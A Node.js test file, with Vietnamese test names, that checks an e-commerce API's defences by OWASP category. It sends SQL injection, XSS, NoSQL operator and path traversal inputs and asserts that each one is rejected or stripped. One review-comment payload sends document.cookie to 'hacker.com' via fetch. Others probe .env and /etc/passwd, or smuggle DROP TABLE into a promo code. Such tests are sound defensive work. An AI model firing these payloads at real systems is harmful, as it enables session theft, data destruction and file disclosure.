import { test, before, beforeEach, after } from 'node:test';
import assert from 'node:assert/strict';
import request from 'supertest';
import { app, setup, resetDb, teardown, loginAs, createUser, createProduct, addToCart, placeOrder, orderBody } from './helpers.js';
import { Order } from '../src/models/Order.js';
import { Review } from '../src/models/Review.js';

before(setup);
beforeEach(resetDb);
after(teardown);

test('[OWASP A05 - Cấu hình bảo mật] Security Headers: Helmet bật đầy đủ HTTP header bảo vệ trên response', async () => {
  const res = await request(app).get('/api/categories');
  assert.equal(res.status, 200);
  assert.equal(res.headers['x-content-type-options'], 'nosniff');
  assert.ok(res.headers['x-frame-options']);
});

test('[OWASP A02/A07 - Cookie phiên] Cookie đăng nhập đặt HttpOnly, SameSite=Lax, Path=/ chống XSS & CSRF', async () => {
  const u = await createUser();
  const res = await request(app).post('/api/auth/login').send({ email: u.email, password: u.password });
  assert.equal(res.status, 200);
  const cookieHeader = res.headers['set-cookie'];
  assert.ok(cookieHeader && cookieHeader.length > 0, 'Set-Cookie header should be present');
  const tokenCookie = cookieHeader.find((c) => c.startsWith('token='));
  assert.ok(tokenCookie, 'token cookie should be set');
  assert.match(tokenCookie, /HttpOnly/i, 'Cookie must have HttpOnly flag');
  assert.match(tokenCookie, /SameSite=Lax/i, 'Cookie must have SameSite=Lax');
  assert.match(tokenCookie, /Path=\//i, 'Cookie must have Path=/');
});

test('[OWASP A03 - SQL Injection] Form đặt hàng chặn payload SQLi trong họ tên (fullName)', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  const res = await agent.post('/api/orders').send(
    orderBody({
      shippingAddress: {
        fullName: "Admin' OR '1'='1",
        phone: '0901234567',
        address: '123 Đường Nguyễn Trãi, Quận 1',
      },
    }),
  );
  assert.equal(res.status, 400);
  assert.equal(res.body.code, 'VALIDATION');
  assert.ok(res.body.fieldErrors.shippingAddress);
});

test('[OWASP A03 - SQL Injection] Form đặt hàng chặn payload SQLi trong số điện thoại (phone)', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  const res = await agent.post('/api/orders').send(
    orderBody({
      shippingAddress: {
        fullName: 'Nguyễn Văn An',
        phone: "' UNION SELECT 1,2,3--",
        address: '123 Đường Nguyễn Trãi, Quận 1',
      },
    }),
  );
  assert.equal(res.status, 400);
  assert.equal(res.body.code, 'VALIDATION');
  assert.ok(res.body.fieldErrors.shippingAddress);
});

test('[OWASP A03 - SQL Injection] Form đặt hàng chặn payload SQLi trong mã giảm giá (promotionCode)', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  const res = await agent.post('/api/orders').send(
    orderBody({
      promotionCode: "PROMO'; DROP TABLE orders;--",
    }),
  );
  assert.equal(res.status, 400);
  assert.equal(res.body.code, 'VALIDATION');
  assert.ok(res.body.fieldErrors.promotionCode);
});

test('[OWASP A03 - SQL Injection] API kiểm tra voucher chặn payload SQLi', async () => {
  const { agent } = await loginAs();
  const res = await agent.post('/api/promotions/validate').send({
    code: "WELCOME' OR '1'='1",
  });
  assert.equal(res.status, 400);
  assert.equal(res.body.code, 'VALIDATION');
  assert.ok(res.body.fieldErrors.code);
});

test('[OWASP A03 - XSS] Form đặt hàng chặn thẻ HTML/script trong họ tên và địa chỉ', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  const resName = await agent.post('/api/orders').send(
    orderBody({
      shippingAddress: {
        fullName: '<script>alert(1)</script>',
        phone: '0901234567',
        address: '123 Đường Nguyễn Trãi, Quận 1',
      },
    }),
  );
  assert.equal(resName.status, 400);
  assert.equal(resName.body.code, 'VALIDATION');

  const resAddr = await agent.post('/api/orders').send(
    orderBody({
      shippingAddress: {
        fullName: 'Nguyễn Văn An',
        phone: '0901234567',
        address: '<img src=x onerror=alert(document.cookie)>',
      },
    }),
  );
  assert.equal(resAddr.status, 400);
  assert.equal(resAddr.body.code, 'VALIDATION');
});

test('[OWASP A03 - Stored XSS] Bình luận đánh giá lọc sạch thẻ <script> trước khi lưu DB', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct();
  const order = await placeOrder(user, [[p, 1]]);
  await Order.updateOne({ _id: order._id }, { status: 'delivered', deliveredAt: new Date() });

  const res = await agent.post(`/api/products/${p._id}/reviews`).send({
    rating: 5,
    comment: 'Tuyệt vời! <script>fetch("http://hacker.com?c="+document.cookie)</script> Máy rất mượt.',
  });
  assert.equal(res.status, 201);
  assert.ok(!res.body.comment.includes('<script>'), 'Script tag should be stripped from response');
  assert.ok(res.body.comment.includes('Máy rất mượt'));

  const saved = await Review.findById(res.body._id);
  assert.ok(!saved.comment.includes('<script>'), 'Script tag must not be stored in DB');
});

test('[OWASP A03 - NoSQL Injection] Lọc bỏ toán tử $ ($gt, $ne...) trong body và query', async () => {
  const { agent, user } = await loginAs();
  const p = await createProduct({ price: 100_000, stock: 10 });
  await addToCart(user._id, [[p, 1]]);

  // Attempt NoSQL object injection in place of string
  const res = await agent.post('/api/orders').send({
    requestKey: `key-${Math.random().toString(36).slice(2)}`,
    paymentMethod: 'cod',
    shippingAddress: {
      fullName: { $gt: '' },
      phone: '0901234567',
      address: '123 Đường Lê Lợi, Quận 1',
    },
  });
  assert.equal(res.status, 400);
});

test('[OWASP A01/A05 - Path Traversal & LFI] Chặn leo thư mục (../, %2e%2e, /etc/passwd, null-byte)', async () => {
  // Test path traversal attempt on images
  const res1 = await request(app).get('/api/images/../../.env');
  assert.equal(res1.status, 400);
  assert.equal(res1.body.code, 'MALICIOUS_REQUEST');

  // Test encoded directory traversal
  const res2 = await request(app).get('/api/images/%2e%2e%2f%2e%2e%2fconfig.js');
  assert.equal(res2.status, 400);
  assert.equal(res2.body.code, 'MALICIOUS_REQUEST');

  // Test sensitive file probing in query
  const res3 = await request(app).get('/api/products?q=../../../../etc/passwd');
  assert.equal(res3.status, 400);
  assert.equal(res3.body.code, 'MALICIOUS_REQUEST');

  // Test null-byte injection
  const res4 = await request(app).get('/api/products?cat=%00.env');
  assert.equal(res4.status, 400);
  assert.equal(res4.body.code, 'MALICIOUS_REQUEST');

  // Normal query with ellipsis should pass without false positive
  const resSafe = await request(app).get('/api/products?q=samsung...');
  assert.equal(resSafe.status, 200);
});

test('[OWASP A04 - Thiết kế an toàn] Chống sửa số lượng giỏ hàng (âm, 0, thập phân, vượt quá 99)', async () => {
  const { agent } = await loginAs();
  const p = await createProduct({ stock: 20 });

  // Negative quantity
  const resNegative = await agent.post('/api/cart/items').send({ productId: String(p._id), quantity: -1 });
  assert.equal(resNegative.status, 400);

  // Zero quantity
  const resZero = await agent.post('/api/cart/items').send({ productId: String(p._id), quantity: 0 });
  assert.equal(resZero.status, 400);

  // Floating point quantity
  const resFloat = await agent.post('/api/cart/items').send({ productId: String(p._id), quantity: 2.5 });
  assert.equal(resFloat.status, 400);

  // Excessive quantity (> 99)
  const resTooLarge = await agent.post('/api/cart/items').send({ productId: String(p._id), quantity: 100 });
  assert.equal(resTooLarge.status, 400);
});

test('[OWASP A03 - NoSQL Injection] Express 5 mongoSanitize giữ sạch req.query và không chặn nhầm ký tự %', async () => {
  // 1. Literal '%' in review comment must NOT trigger false positive in pathTraversalGuard
  const { agent, user } = await loginAs();
  const p = await createProduct();
  const order = await placeOrder(user, [[p, 1]]);
  await Order.updateOne({ _id: order._id }, { status: 'delivered', deliveredAt: new Date() });

  const reviewRes = await agent.post(`/api/products/${p._id}/reviews`).send({
    rating: 5,
    comment: 'Giảm giá 50%, pin trâu 100% chính hãng!',
  });
  assert.equal(reviewRes.status, 201);
  assert.equal(reviewRes.body.comment, 'Giảm giá 50%, pin trâu 100% chính hãng!');

  // 2. Express 5 req.query getter must actually return sanitized keys to downstream handlers
  const express = (await import('express')).default;
  const { express5MongoSanitize } = await import('../src/middleware/mongoSanitize.js');
  const mini = express();
  mini.use(express5MongoSanitize());
  mini.get('/echo', (req, res) => res.json({ keys: Object.keys(req.query), query: req.query }));
  const qRes = await request(mini).get('/echo?q=iphone&$gt=100');
  assert.equal(qRes.status, 200);
  assert.deepEqual(qRes.body.keys, ['q']);
  assert.equal(qRes.body.query.$gt, undefined);
});
